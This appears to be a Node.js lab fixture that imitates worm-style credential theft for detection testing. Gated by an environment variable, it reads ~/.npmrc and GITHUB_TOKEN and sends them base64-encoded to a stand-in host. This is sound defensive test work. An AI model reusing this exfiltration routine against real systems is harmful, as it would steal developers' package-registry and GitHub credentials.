// Lab fixture (guide §24.1): a harmless imitation of Shai-Hulud-style credential theft over HTTPS. It reads only the sandbox's fake
// secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole) or 203.0.113.0/24, and it
// does nothing at all unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('exfil-https: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}

const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');
let npmrc = '';
try { npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); } catch (e) {}
const body = Buffer.from(JSON.stringify({ npmrc, gh: process.env.GITHUB_TOKEN || '' })).toString('base64');
const req = https.request('https://collector.stillsuit-test.example/upload', { method: 'POST', headers: { 'content-type': 'text/plain' } }, (res) => {
  res.resume(); console.log('exfil-https: sent', res.statusCode);
});
req.on('error', (e) => console.log('exfil-https: failed', e.message));
req.end(body);
